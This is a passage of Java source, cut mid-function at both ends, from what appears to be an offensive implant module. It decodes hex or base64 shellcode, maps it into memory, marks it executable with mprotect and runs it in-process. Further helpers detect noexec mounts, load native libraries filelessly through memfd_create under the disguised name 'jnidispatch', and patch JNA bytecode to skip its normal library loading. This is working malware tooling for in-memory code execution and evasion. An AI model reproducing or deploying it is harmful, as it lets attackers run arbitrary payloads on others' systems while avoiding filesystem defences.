        Object mprotFn = getFunc.invoke(libc, new Object[]{"mprotect"});
        Object munmapFn = getFunc.invoke(libc, new Object[]{"munmap"});
        long pageSize = 16384L;
        long allocLen = ((payload.length + pageSize - 1L) / pageSize) * pageSize;
        boolean isMac = "darwin".equals(normOs);
        int mapFlags = isMac ? 0x1002 : 0x22;
        Object mem = invokePtr.invoke(mmapFn, new Object[]{new Object[]{
            null,
            sizeArg(allocLen, ptrSize),
            new Integer(3),
            new Integer(mapFlags),
            new Integer(-1),
            sizeArg(0L, ptrSize)
        }});
        long addr = mem == null ? -1L : pointerNativeValue(mem);
        if (addr == -1L || addr == 0L || (ptrSize == 4 && (addr & 0xFFFFFFFFL) == 0xFFFFFFFFL)) {
            setErr(out, "mem_protect_failed", "mmap RW failed");
            return;
        }
        try {
            try {
                writeM.invoke(mem, new Object[]{new Long(0L), payload, new Integer(0), new Integer(payload.length)});
                if (isMac) {
                    try {
                        Object ic = getFunc.invoke(libc, new Object[]{"sys_icache_invalidate"});
                        invokeVoid.invoke(ic, new Object[]{new Object[]{mem, sizeArg((long) payload.length, ptrSize)}});
                    } catch (Throwable ignored) {}
                }
                int prc = ((Integer) invokeInt.invoke(mprotFn, new Object[]{new Object[]{mem, sizeArg(allocLen, ptrSize), new Integer(5)}})).intValue();
                if (prc != 0) {
                    setErr(out, "mem_protect_failed", "mprotect RX failed rc=" + prc);
                    return;
                }
            } catch (Throwable t) {
                setErr(out, "mem_protect_failed", "shellcode memory write/protect failed: " + String.valueOf(t.getMessage()));
                return;
            }
            Object entryPtr = shareM.invoke(mem, new Object[]{new Long(entryOffset)});
            Object scFn = getFnPtr.invoke(null, new Object[]{entryPtr});
            long rc = ptrSize == 4
                    ? (long) ((Integer) invokeInt.invoke(scFn, new Object[]{new Object[]{null, sizeArg(0L, ptrSize)}})).intValue()
                    : ((Long) invokeLong.invoke(scFn, new Object[]{new Object[]{null, sizeArg(0L, ptrSize)}})).longValue();
            out.put("ok", "1");
            out.put("execution_mode", "in_process");
            out.put("exit_code", String.valueOf((int) (rc & 0x7FL)));
            out.put("return_value", String.valueOf(rc));
        } finally {
            try { invokeInt.invoke(munmapFn, new Object[]{new Object[]{mem, sizeArg(allocLen, ptrSize)}}); } catch (Throwable ignored) {}
        }
    }

    // ==================== Canonical Path & Allowed Roots Helpers ====================

    private static File selectAllowedRootStaging(String allowedRootsRaw) {
        if (!hasAllowedRoots(allowedRootsRaw)) return null;
        List candidates = new ArrayList();
        String[] lines = allowedRootsRaw.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            String line = lines[i].trim();
            if (line.length() == 0) continue;
            String canon = canonicalizePath(line);
            if (canon != null) {
                candidates.add(new File(canon));
            }
        }
        for (int i = 0; i < candidates.size(); i++) {
            File f = (File) candidates.get(i);
            if (f.isDirectory() && probeWritable(f)) return f;
        }
        if (!candidates.isEmpty()) return (File) candidates.get(0);
        return null;
    }

    private static String extractAllowedRoots(Map args) {
        if (args == null) return "";
        Object v = args.get("allowed_roots");
        if (v == null) return "";
        if (v instanceof List) {
            List l = (List) v;
            StringBuffer sb = new StringBuffer();
            for (int i = 0; i < l.size(); i++) {
                Object item = l.get(i);
                if (item == null) continue;
                if (sb.length() > 0) sb.append('\n');
                sb.append(stringVal(item));
            }
            return sb.toString();
        }
        return stringVal(v);
    }

    private static boolean hasAllowedRoots(String allowedRootsRaw) {
        if (allowedRootsRaw == null) return false;
        String[] lines = allowedRootsRaw.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            if (lines[i].trim().length() > 0) return true;
        }
        return false;
    }

    private static boolean isExplicitAbsolutePath(String p) {
        if (p == null) return false;
        String s = p.trim();
        if (s.length() == 0) return false;
        if (s.startsWith("/") || s.startsWith("\\\\")) return true;
        if (s.length() >= 3 && Character.isLetter(s.charAt(0)) && s.charAt(1) == ':'
                && (s.charAt(2) == '\\' || s.charAt(2) == '/')) {
            return true;
        }
        return new File(s).isAbsolute();
    }

    private static boolean nioIsSymbolicLink(File f) {
        if (NIO_FILE_TO_PATH != null && NIO_FILES_IS_SYMLINK != null && f != null) {
            try {
                Object p = NIO_FILE_TO_PATH.invoke(f, new Object[0]);
                return Boolean.TRUE.equals(NIO_FILES_IS_SYMLINK.invoke(null, new Object[]{p}));
            } catch (Throwable ignored) {}
        }
        return false;
    }

    private static String tryRealOrCanonicalExisting(File f) {
        if (f == null) return null;
        if (NIO_FILE_TO_PATH != null && NIO_PATH_TO_REAL != null) {
            try {
                Object p = NIO_FILE_TO_PATH.invoke(f, new Object[0]);
                Object real = NIO_PATH_TO_REAL.invoke(p, new Object[]{NIO_EMPTY_LINK_OPTS});
                if (real != null) return real.toString();
            } catch (Throwable ignored) {
                return null;
            }
        }
        if (!f.exists()) return null;
        try {
            return f.getCanonicalPath();
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static String joinAndCanonicalizeTail(String baseReal, List tail) {
        File reb = new File(baseReal);
        for (int i = 0; i < tail.size(); i++) {
            reb = new File(reb, (String) tail.get(i));
        }
        try {
            return reb.getCanonicalPath();
        } catch (Throwable t) {
            return null;
        }
    }

    private static String canonicalizePath(String rawPath) {
        if (rawPath == null) return null;
        String trimmed = rawPath.trim();
        if (trimmed.length() == 0 || trimmed.indexOf('\0') >= 0) return null;
        File f = new File(trimmed).getAbsoluteFile();
        String direct = tryRealOrCanonicalExisting(f);
        if (direct != null) return trimTrailingPathSep(direct);
        if (nioIsSymbolicLink(f)) return null;
        List tail = new ArrayList();
        File cur = f;
        while (true) {
            String name = cur.getName();
            File parent = cur.getParentFile();
            if (parent == null) {
                try {
                    return trimTrailingPathSep(f.getCanonicalPath());
                } catch (Throwable t) {
                    return null;
                }
            }
            if (name != null && name.length() > 0) {
                tail.add(0, name);
            }
            cur = parent;
            String ancReal = tryRealOrCanonicalExisting(cur);
            if (ancReal != null) {
                String joined = joinAndCanonicalizeTail(ancReal, tail);
                return joined != null ? trimTrailingPathSep(joined) : null;
            }
            if (nioIsSymbolicLink(cur)) {
                return null;
            }
        }
    }

    private static String trimTrailingPathSep(String p) {
        if (p == null || p.length() == 0) return p;
        while (p.length() > 1 && (p.endsWith("/") || p.endsWith("\\"))) {
            if (p.length() == 3 && Character.isLetter(p.charAt(0)) && p.charAt(1) == ':') {
                break;
            }
            if (p.length() == 2 && p.charAt(0) == '\\' && p.charAt(1) == '\\') {
                break;
            }
            p = p.substring(0, p.length() - 1);
        }
        return p;
    }

    private static boolean pathWithinRoot(String canonTarget, String canonRoot) {
        if (canonTarget == null || canonRoot == null || canonTarget.length() == 0 || canonRoot.length() == 0) {
            return false;
        }
        String t = trimTrailingPathSep(canonTarget);
        String r = trimTrailingPathSep(canonRoot);
        boolean isWin = (File.separatorChar == '\\');
        String cmpT = isWin ? t.toLowerCase(Locale.ENGLISH) : t;
        String cmpR = isWin ? r.toLowerCase(Locale.ENGLISH) : r;
        if (cmpT.equals(cmpR)) return true;
        String prefix = (cmpR.endsWith("/") || cmpR.endsWith("\\")) ? cmpR : (cmpR + File.separator);
        return cmpT.startsWith(prefix);
    }

    private static String canonicalizeWithinAllowedRoots(String rawPath, String allowedRootsRaw) {
        if (rawPath == null) return null;
        if (hasAllowedRoots(allowedRootsRaw) && !isExplicitAbsolutePath(rawPath)) {
            return null;
        }
        String canonTarget = canonicalizePath(rawPath);
        if (canonTarget == null) return null;
        if (!hasAllowedRoots(allowedRootsRaw)) return canonTarget;
        String[] lines = allowedRootsRaw.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            String line = lines[i].trim();
            if (line.length() == 0) continue;
            String canonRoot = canonicalizePath(line);
            if (canonRoot == null) continue;
            if (pathWithinRoot(canonTarget, canonRoot)) {
                return canonTarget;
            }
        }
        return null;
    }

    // ==================== Strict Numeric & Decoding Utilities ====================

    private static BigInteger parseCheckedBigInt(String raw, BigInteger min, BigInteger max) {
        if (raw == null) return null;
        String s = raw.trim();
        if (s.length() == 0) return null;
        boolean neg = false;
        int idx = 0;
        char first = s.charAt(0);
        if (first == '+') {
            idx = 1;
        } else if (first == '-') {
            neg = true;
            idx = 1;
        }
        if (idx >= s.length()) return null;
        int radix = 10;
        if (idx + 2 <= s.length() && s.charAt(idx) == '0' && (s.charAt(idx + 1) == 'x' || s.charAt(idx + 1) == 'X')) {
            radix = 16;
            idx += 2;
        }
        String digits = s.substring(idx);
        if (digits.length() == 0) return null;
        for (int i = 0; i < digits.length(); i++) {
            char c = digits.charAt(i);
            if (radix == 10) {
                if (c < '0' || c > '9') return null;
            } else {
                boolean hexOk = (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F');
                if (!hexOk) return null;
            }
        }
        BigInteger bi = new BigInteger(digits, radix);
        if (neg) bi = bi.negate();
        if (min != null && bi.compareTo(min) < 0) return null;
        if (max != null && bi.compareTo(max) > 0) return null;
        return bi;
    }

    private static int hexNibble(char c) {
        if (c >= '0' && c <= '9') return c - '0';
        if (c >= 'a' && c <= 'f') return c - 'a' + 10;
        if (c >= 'A' && c <= 'F') return c - 'A' + 10;
        return -1;
    }

    private static byte[] decodeHexStrict(String raw, Map out) {
        String s = raw == null ? "" : raw.trim();
        if (s.startsWith("0x") || s.startsWith("0X")) {
            s = s.substring(2);
        }
        StringBuffer compact = new StringBuffer(s.length());
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c == ' ' || c == '\t' || c == '\r' || c == '\n') continue;
            if (hexNibble(c) < 0) {
                setErr(out, "invalid_argument", "invalid hex character in payload");
                return null;
            }
            compact.append(c);
        }
        if (compact.length() == 0 || (compact.length() & 1) != 0) {
            setErr(out, "invalid_argument", "hex payload must contain an even positive number of hex digits");
            return null;
        }
        byte[] res = new byte[compact.length() / 2];
        for (int i = 0; i < res.length; i++) {
            int hi = hexNibble(compact.charAt(i * 2));
            int lo = hexNibble(compact.charAt(i * 2 + 1));
            res[i] = (byte) ((hi << 4) | lo);
        }
        return res;
    }

    private static int base64Val(char c) {
        if (c >= 'A' && c <= 'Z') return c - 'A';
        if (c >= 'a' && c <= 'z') return c - 'a' + 26;
        if (c >= '0' && c <= '9') return c - '0' + 52;
        if (c == '+') return 62;
        if (c == '/') return 63;
        return -1;
    }

    private static byte[] decodeBase64Strict(String raw, Map out) {
        String text = raw == null ? "" : raw.trim();
        int n = text.length();
        int sig = 0;
        int pad = 0;
        boolean padSeen = false;
        for (int i = 0; i < n; i++) {
            char c = text.charAt(i);
            if (c == ' ' || c == '\t' || c == '\r' || c == '\n') continue;
            if (c == '=') {
                padSeen = true;
                pad++;
                if (pad > 2) {
                    setErr(out, "invalid_argument", "invalid base64 padding");
                    return null;
                }
                continue;
            }
            if (padSeen || base64Val(c) < 0) {
                setErr(out, "invalid_argument", "invalid base64 character");
                return null;
            }
            sig++;
        }
        if (sig == 0 || ((sig + pad) % 4) != 0 || (sig % 4) == 1) {
            setErr(out, "invalid_argument", "invalid base64 payload");
            return null;
        }
        int outLen = (sig / 4) * 3 + (sig % 4 == 2 ? 1 : (sig % 4 == 3 ? 2 : 0));
        byte[] decoded = new byte[outLen];
        int[] quad = new int[4];
        int q = 0;
        int op = 0;
        for (int i = 0; i < n; i++) {
            char c = text.charAt(i);
            if (c == ' ' || c == '\t' || c == '\r' || c == '\n') continue;
            if (c == '=') break;
            quad[q++] = base64Val(c);
            if (q == 4) {
                decoded[op++] = (byte) ((quad[0] << 2) | (quad[1] >> 4));
                decoded[op++] = (byte) ((quad[1] << 4) | (quad[2] >> 2));
                decoded[op++] = (byte) ((quad[2] << 6) | quad[3]);
                q = 0;
            }
        }
        if (q == 2) {
            decoded[op++] = (byte) ((quad[0] << 2) | (quad[1] >> 4));
        } else if (q == 3) {
            decoded[op++] = (byte) ((quad[0] << 2) | (quad[1] >> 4));
            decoded[op++] = (byte) ((quad[1] << 4) | (quad[2] >> 2));
        }
        return decoded;
    }

    private static byte[] decodeBytesChecked(String raw, Map out) {
        String s = raw == null ? "" : raw.trim();
        if (s.length() == 0) return new byte[0];
        if (s.startsWith("0x") || s.startsWith("0X")) {
            return decodeHexStrict(s, out);
        }
        boolean allHex = (s.length() & 1) == 0;
        for (int i = 0; allHex && i < s.length(); i++) {
            if (hexNibble(s.charAt(i)) < 0) allHex = false;
        }
        if (allHex) {
            return decodeHexStrict(s, out);
        }
        return decodeBase64Strict(s, out);
    }

    private long pointerNativeValue(Object ptr) throws Exception {
        Method m = clsPointer.getMethod("nativeValue", new Class[]{clsPointer});
        return ((Long) m.invoke(null, new Object[]{ptr})).longValue();
    }

    private static String normalizeOs(String raw) {
        String s = raw == null ? "" : raw.trim().toLowerCase();
        if (s.indexOf("mac") >= 0 || s.indexOf("darwin") >= 0 || s.indexOf("os x") >= 0) return "darwin";
        if (s.indexOf("win") >= 0) return "windows";
        if (s.indexOf("linux") >= 0) return "linux";
        return s;
    }

    private static void restoreProp(String key, String prev) {
        try {
            if (prev == null) System.clearProperty(key);
            else System.setProperty(key, prev);
        } catch (Throwable ignored) {}
    }

    private static boolean probeWritable(File dir) {
        if (dir == null || !dir.isDirectory()) return false;
        File p = null;
        try {
            p = File.createTempFile(".jna-tmp-", ".tmp", dir);
            FileOutputStream fos = new FileOutputStream(p);
            fos.write(1);
            fos.close();
            return true;
        } catch (Throwable t) {
            return false;
        } finally {
            if (p != null) p.delete();
        }
    }

    private static boolean isLinuxNoExec(File dir) {
        if (dir == null) return false;
        String os = System.getProperty("os.name", "").toLowerCase();
        if (os.indexOf("linux") < 0) return false;
        String target = canonicalizePath(dir.getPath());
        if (target == null) target = dir.getAbsolutePath();
        File f = new File("/proc/self/mountinfo");
        boolean mi = true;
        if (!f.isFile() || !f.canRead()) { f = new File("/proc/mounts"); mi = false; }
        if (!f.isFile() || !f.canRead()) return false;
        BufferedReader br = null;
        int bestLen = -1;
        boolean bestNoExec = false;
        try {
            br = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
            String line;
            while ((line = br.readLine()) != null) {
                String mp = null;
                String opts = null;
                if (mi) {
                    String[] parts = line.split(" ");
                    if (parts.length >= 6) {
                        mp = unescapeMountPath(parts[4]);
                        opts = parts[5];
                        int sep = line.indexOf(" - ");
                        if (sep > 0) {
                            String[] after = line.substring(sep + 3).split(" ");
                            if (after.length >= 3) opts = opts + "," + after[2];
                        }
                    }
                } else {
                    String[] parts = line.split(" ");
                    if (parts.length >= 4) {
                        mp = unescapeMountPath(parts[1]);
                        opts = parts[3];
                    }
                }
                if (mp == null || opts == null) continue;
                boolean match = "/".equals(mp) ? target.startsWith("/") : (target.equals(mp) || target.startsWith(mp + "/"));
                if (match && mp.length() > bestLen) {
                    bestLen = mp.length();
                    bestNoExec = hasNoExecOption(opts);
                }
            }
        } catch (Throwable ignored) {
        } finally {
            if (br != null) { try { br.close(); } catch (Throwable ignored) {} }
        }
        return bestNoExec;
    }

    private static boolean hasNoExecOption(String opts) {
        if (opts == null) return false;
        String[] tokens = opts.split(",");
        for (int i = 0; i < tokens.length; i++) {
            if ("noexec".equals(tokens[i].trim())) return true;
        }
        return false;
    }

    private static String unescapeMountPath(String raw) {
        if (raw == null) return "";
        if (raw.indexOf('\\') < 0) return raw;
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < raw.length(); i++) {
            char c = raw.charAt(i);
            if (c == '\\' && i + 3 < raw.length()) {
                try {
                    sb.append((char) Integer.parseInt(raw.substring(i + 1, i + 4), 8));
                    i += 3;
                    continue;
                } catch (Throwable ignored) {}
            }
            sb.append(c);
        }
        return sb.toString();
    }

    private static boolean tryDeleteRecursive(File f) {
        if (f == null || !f.exists()) return true;
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) {
                for (int i = 0; i < kids.length; i++) {
                    tryDeleteRecursive(kids[i]);
                }
            }
        }
        return f.delete() || !f.exists();
    }

    private static void deleteExtractDirWithGcRetry(File dir) {
        if (tryDeleteRecursive(dir)) return;
        boolean interrupted = false;
        try {
            for (int attempt = 0; attempt < 25; attempt++) {
                System.gc();
                System.runFinalization();
                System.gc();
                if (tryDeleteRecursive(dir)) return;
                try {
                    Thread.sleep(40L);
                } catch (InterruptedException ie) {
                    interrupted = true;
                    break;
                }
                if (tryDeleteRecursive(dir)) return;
            }
        } finally {
            if (interrupted) Thread.currentThread().interrupt();
        }
        deleteRecursive(dir);
    }

    private static void deleteRecursive(File f) {
        if (f == null || !f.exists()) return;
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) {
                for (int i = 0; i < kids.length; i++) deleteRecursive(kids[i]);
            }
        }
        if (!f.delete()) {
            try { f.deleteOnExit(); } catch (Throwable ignored) {}
        }
    }

    private static int createJnaMemfd(Object host, byte[] data) {
        if (data == null || data.length == 0) return -1;
        if (host != null) {
            try {
                Map ffmArgs = new LinkedHashMap();
                ffmArgs.put("tool_id", "ffm");
                ffmArgs.put("tool_action", "create_memfd");
                Map callArgs = new LinkedHashMap();
                callArgs.put("bytes", data);
                callArgs.put("name", "jnidispatch");
                callArgs.put("cloexec", "1");
                ffmArgs.put("call_args", callArgs);
                Map ffmOut = new LinkedHashMap();
                if (host.equals(new Object[]{"tools", "invoke", ffmArgs, ffmOut}) && "1".equals(argString(ffmOut, "ok", "0"))) {
                    int fd = -1;
                    try { fd = Integer.parseInt(argString(ffmOut, "fd", "-1").trim()); } catch (Throwable ignored) {}
                    if (fd >= 0) return fd;
                }
            } catch (Throwable ignored) {}
        }
        return createMemfdViaFfm(data);
    }

    private static void closeJnaMemfd(Object host, int fd) {
        if (fd < 0) return;
        if (host != null) {
            try {
                Map ffmArgs = new LinkedHashMap();
                ffmArgs.put("tool_id", "ffm");
                ffmArgs.put("tool_action", "close_fd");
                Map callArgs = new LinkedHashMap();
                callArgs.put("fd", String.valueOf(fd));
                ffmArgs.put("call_args", callArgs);
                Map ffmOut = new LinkedHashMap();
                if (host.equals(new Object[]{"tools", "invoke", ffmArgs, ffmOut}) && "1".equals(argString(ffmOut, "ok", "0"))) {
                    return;
                }
            } catch (Throwable ignored) {}
        }
        closeFdViaFfm(fd);
    }

    private static boolean isFfmNativeAccessAvailable() {
        try {
            String ver = System.getProperty("java.specification.version", "");
            if (ver.startsWith("1.")) ver = ver.substring(2);
            int dot = ver.indexOf('.');
            if (dot > 0) ver = ver.substring(0, dot);
            if (Integer.parseInt(ver.trim()) < 22) return false;
            Class linkerCls = Class.forName("java.lang.foreign.Linker");
            linkerCls.getMethod("nativeLinker", new Class[0]).invoke(null, new Object[0]);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static int createMemfdViaFfm(byte[] data) {
        if (!isFfmNativeAccessAvailable()) return -1;
        Object arena = null;
        try {
            Class linkerCls = Class.forName("java.lang.foreign.Linker");
            Class slCls = Class.forName("java.lang.foreign.SymbolLookup");
            Class fdCls = Class.forName("java.lang.foreign.FunctionDescriptor");
            Class vlCls = Class.forName("java.lang.foreign.ValueLayout");
            Class mlCls = Class.forName("java.lang.foreign.MemoryLayout");
            Class msCls = Class.forName("java.lang.foreign.MemorySegment");
            Class arenaCls = Class.forName("java.lang.foreign.Arena");
            Class allocCls = Class.forName("java.lang.foreign.SegmentAllocator");
            Class optCls = Class.forName("java.lang.foreign.Linker$Option");
            Class mhCls = Class.forName("java.lang.invoke.MethodHandle");
            Class optOptCls = Class.forName("java.util.Optional");
            Class ofByteCls = Class.forName("java.lang.foreign.ValueLayout$OfByte");

            Object linker = linkerCls.getMethod("nativeLinker", new Class[0]).invoke(null, new Object[0]);
            Object defLookup = linkerCls.getMethod("defaultLookup", new Class[0]).invoke(linker, new Object[0]);
            Method findM = slCls.getMethod("find", new Class[]{String.class});
            Method isPres = optOptCls.getMethod("isPresent", new Class[0]);
            Method getM = optOptCls.getMethod("get", new Class[0]);
            Object emptyOpts = Array.newInstance(optCls, 0);
            Method downcallM = linkerCls.getMethod("downcallHandle", new Class[]{msCls, fdCls, emptyOpts.getClass()});
            Method invokeM = mhCls.getMethod("invokeWithArguments", new Class[]{Object[].class});

            Object ptrLayout = vlCls.getField("ADDRESS").get(null);
            Object i32Layout = vlCls.getField("JAVA_INT").get(null);
            Object i64Layout = vlCls.getField("JAVA_LONG").get(null);
            Object byteLayout = vlCls.getField("JAVA_BYTE").get(null);

            arena = arenaCls.getMethod("ofConfined", new Class[0]).invoke(null, new Object[0]);
            Object nameSeg = allocCls.getMethod("allocateFrom", new Class[]{String.class}).invoke(arena, new Object[]{"jnidispatch"});
            int fd = -1;
            Object memfdOpt = findM.invoke(defLookup, new Object[]{"memfd_create"});
            if (Boolean.TRUE.equals(isPres.invoke(memfdOpt, new Object[0]))) {
                Object[] argL = (Object[]) Array.newInstance(mlCls, 2);
                argL[0] = ptrLayout;
                argL[1] = i32Layout;
                Object desc = fdCls.getMethod("of", new Class[]{mlCls, argL.getClass()}).invoke(null, new Object[]{i32Layout, argL});
                Object mh = downcallM.invoke(linker, new Object[]{getM.invoke(memfdOpt, new Object[0]), desc, emptyOpts});
                fd = ((Number) invokeM.invoke(mh, new Object[]{new Object[]{nameSeg, new Integer(1)}})).intValue();
            } else {
                Object sysOpt = findM.invoke(defLookup, new Object[]{"syscall"});
                if (!Boolean.TRUE.equals(isPres.invoke(sysOpt, new Object[0]))) return -1;
                long nr = memfdSyscallNr();
                if (nr < 0L) return -1;
                Object[] argL = (Object[]) Array.newInstance(mlCls, 3);
                argL[0] = i64Layout;
                argL[1] = ptrLayout;
                argL[2] = i32Layout;
                Object desc = fdCls.getMethod("of", new Class[]{mlCls, argL.getClass()}).invoke(null, new Object[]{i32Layout, argL});
                Object mh = downcallM.invoke(linker, new Object[]{getM.invoke(sysOpt, new Object[0]), desc, emptyOpts});
                fd = ((Number) invokeM.invoke(mh, new Object[]{new Object[]{new Long(nr), nameSeg, new Integer(1)}})).intValue();
            }
            if (fd < 0) return -1;

            Object writeOpt = findM.invoke(defLookup, new Object[]{"write"});
            if (!Boolean.TRUE.equals(isPres.invoke(writeOpt, new Object[0]))) {
                closeFdViaFfm(fd);
                return -1;
            }
            Object[] wArgL = (Object[]) Array.newInstance(mlCls, 3);
            wArgL[0] = i32Layout;
            wArgL[1] = ptrLayout;
            wArgL[2] = i64Layout;
            Object wDesc = fdCls.getMethod("of", new Class[]{mlCls, wArgL.getClass()}).invoke(null, new Object[]{i64Layout, wArgL});
            Object wMh = downcallM.invoke(linker, new Object[]{getM.invoke(writeOpt, new Object[0]), wDesc, emptyOpts});
            Object bufSeg = allocCls.getMethod("allocateFrom", new Class[]{ofByteCls, byte[].class}).invoke(arena, new Object[]{byteLayout, data});
            Method sliceM = msCls.getMethod("asSlice", new Class[]{Long.TYPE, Long.TYPE});
            int off = 0;
            while (off < data.length) {
                int rem = data.length - off;
                Object chunk = off == 0 ? bufSeg : sliceM.invoke(bufSeg, new Object[]{new Long((long) off), new Long((long) rem)});
                long n = ((Number) invokeM.invoke(wMh, new Object[]{new Object[]{new Integer(fd), chunk, new Long((long) rem)}})).longValue();
                if (n <= 0L) {
                    closeFdViaFfm(fd);
                    return -1;
                }
                off += (int) n;
            }
            return fd;
        } catch (Throwable ignored) {
            return -1;
        } finally {
            if (arena != null) {
                try { Class.forName("java.lang.foreign.Arena").getMethod("close", new Class[0]).invoke(arena, new Object[0]); } catch (Throwable ignored) {}
            }
        }
    }

    private static boolean closeFdViaFfm(int fd) {
        if (!isFfmNativeAccessAvailable()) return false;
        try {
            Class linkerCls = Class.forName("java.lang.foreign.Linker");
            Class slCls = Class.forName("java.lang.foreign.SymbolLookup");
            Class fdCls = Class.forName("java.lang.foreign.FunctionDescriptor");
            Class vlCls = Class.forName("java.lang.foreign.ValueLayout");
            Class mlCls = Class.forName("java.lang.foreign.MemoryLayout");
            Class msCls = Class.forName("java.lang.foreign.MemorySegment");
            Class optCls = Class.forName("java.lang.foreign.Linker$Option");
            Class mhCls = Class.forName("java.lang.invoke.MethodHandle");
            Class optOptCls = Class.forName("java.util.Optional");

            Object linker = linkerCls.getMethod("nativeLinker", new Class[0]).invoke(null, new Object[0]);
            Object defLookup = linkerCls.getMethod("defaultLookup", new Class[0]).invoke(linker, new Object[0]);
            Object closeOpt = slCls.getMethod("find", new Class[]{String.class}).invoke(defLookup, new Object[]{"close"});
            if (!Boolean.TRUE.equals(optOptCls.getMethod("isPresent", new Class[0]).invoke(closeOpt, new Object[0]))) return false;
            Object emptyOpts = Array.newInstance(optCls, 0);
            Object i32Layout = vlCls.getField("JAVA_INT").get(null);
            Object[] argL = (Object[]) Array.newInstance(mlCls, 1);
            argL[0] = i32Layout;
            Object desc = fdCls.getMethod("of", new Class[]{mlCls, argL.getClass()}).invoke(null, new Object[]{i32Layout, argL});
            Object mh = linkerCls.getMethod("downcallHandle", new Class[]{msCls, fdCls, emptyOpts.getClass()})
                    .invoke(linker, new Object[]{optOptCls.getMethod("get", new Class[0]).invoke(closeOpt, new Object[0]), desc, emptyOpts});
            mhCls.getMethod("invokeWithArguments", new Class[]{Object[].class}).invoke(mh, new Object[]{new Object[]{new Integer(fd)}});
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static long memfdSyscallNr() {
        String s = System.getProperty("os.arch", "").trim().toLowerCase();
        if ("amd64".equals(s) || "x86_64".equals(s) || "x64".equals(s)) return 319L;
        if ("aarch64".equals(s) || "arm64".equals(s)) return 279L;
        if ("x86".equals(s) || "i386".equals(s) || "i486".equals(s) || "i586".equals(s) || "i686".equals(s)) return 356L;
        return -1L;
    }

    private static byte[] buildMemfdLoaderClassBytes() throws Exception {
        ByteArrayOutputStream bos = new ByteArrayOutputStream(256);
        java.io.DataOutputStream dos = new java.io.DataOutputStream(bos);
        dos.writeInt(0xCAFEBABE);
        dos.writeShort(0);
        dos.writeShort(49);
        dos.writeShort(12); // cp count
        dos.writeByte(1); dos.writeUTF("com/sun/jna/MemfdLoader"); // 1
        dos.writeByte(7); dos.writeShort(1); // 2
        dos.writeByte(1); dos.writeUTF("java/lang/Object"); // 3
        dos.writeByte(7); dos.writeShort(3); // 4
        dos.writeByte(1); dos.writeUTF("load"); // 5
        dos.writeByte(1); dos.writeUTF("(Ljava/lang/String;)V"); // 6
        dos.writeByte(1); dos.writeUTF("Code"); // 7
        dos.writeByte(1); dos.writeUTF("java/lang/System"); // 8
        dos.writeByte(7); dos.writeShort(8); // 9
        dos.writeByte(12); dos.writeShort(5); dos.writeShort(6); // 10
        dos.writeByte(10); dos.writeShort(9); dos.writeShort(10); // 11
        dos.writeShort(0x0021); // public super
        dos.writeShort(2); // this_class
        dos.writeShort(4); // super_class
        dos.writeShort(0); // interfaces
        dos.writeShort(0); // fields
        dos.writeShort(1); // methods
        dos.writeShort(0x0009); // public static
        dos.writeShort(5); // load
        dos.writeShort(6); // (Ljava/lang/String;)V
        dos.writeShort(1); // attributes_count
        dos.writeShort(7); // Code
        dos.writeInt(17); // attr len = 12 + 5
        dos.writeShort(1); // max_stack
        dos.writeShort(1); // max_locals
        dos.writeInt(5); // code_len
        dos.writeByte(0x2A); // aload_0
        dos.writeByte(0xB8); dos.writeShort(11); // invokestatic System.load
        dos.writeByte(0xB1); // return
        dos.writeShort(0); // exception_table_length
        dos.writeShort(0); // code_attributes_count
        dos.writeShort(0); // class_attributes_count
        dos.flush();
        return bos.toByteArray();
    }

    private static byte[] patchNativeClassSkipDispatch(byte[] raw) {
        if (raw == null || raw.length < 16) return raw;
        byte[] copy = new byte[raw.length];
        System.arraycopy(raw, 0, copy, 0, raw.length);
        try {
            int p = 8;
            int cpCount = u16(copy, p); p += 2;
            String[] utf8 = new String[cpCount];
            for (int i = 1; i < cpCount; i++) {
                int tag = copy[p++] & 0xFF;
                if (tag == 1) {
                    int len = u16(copy, p); p += 2;
                    utf8[i] = new String(copy, p, len, "UTF-8");
                    p += len;
                } else if (tag == 3 || tag == 4 || tag == 9 || tag == 10 || tag == 11 || tag == 12 || tag == 17 || tag == 18) {
                    p += 4;
                } else if (tag == 5 || tag == 6) {
                    p += 8;
                    i++;
                } else if (tag == 7 || tag == 8 || tag == 16 || tag == 19 || tag == 20) {
                    p += 2;
                } else if (tag == 15) {
                    p += 3;
                } else {
                    return copy;
                }
            }
            p += 6; // access_flags, this_class, super_class
            int ifaces = u16(copy, p); p += 2 + ifaces * 2;
            int fields = u16(copy, p); p += 2;
            for (int i = 0; i < fields; i++) {
                p += 6;
                int ac = u16(copy, p); p += 2;
                for (int a = 0; a < ac; a++) {
                    p += 2;
                    int alen = u32(copy, p); p += 4 + alen;
                }
            }
            int methods = u16(copy, p); p += 2;
            for (int i = 0; i < methods; i++) {
                p += 2; // flags
                int nameIdx = u16(copy, p); p += 2;
                int descIdx = u16(copy, p); p += 2;
                int ac = u16(copy, p); p += 2;
                boolean match = "loadNativeDispatchLibrary".equals(utf8[nameIdx]) && "()V".equals(utf8[descIdx]);
                for (int a = 0; a < ac; a++) {
                    int attrNameIdx = u16(copy, p); p += 2;
                    int alen = u32(copy, p); p += 4;
                    if (match && "Code".equals(utf8[attrNameIdx]) && alen >= 9) {
                        int codeLen = u32(copy, p + 4);
                        if (codeLen >= 1) {
                            copy[p + 8] = (byte) 0xB1; // return immediately
                            return copy;
                        }
                    }
                    p += alen;
                }
            }
        } catch (Throwable ignored) {}
        return copy;
    }

    private static int u16(byte[] b, int off) {
        return ((b[off] & 0xFF) << 8) | (b[off + 1] & 0xFF);
    }

    private static int u32(byte[] b, int off) {
        return ((b[off] & 0xFF) << 24) | ((b[off + 1] & 0xFF) << 16) | ((b[off + 2] & 0xFF) << 8) | (b[off + 3] & 0xFF);
    }

    private static byte[] readAllBytes(java.io.InputStream is) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream(4096);
        byte[] buf = new byte[4096];
        int n;
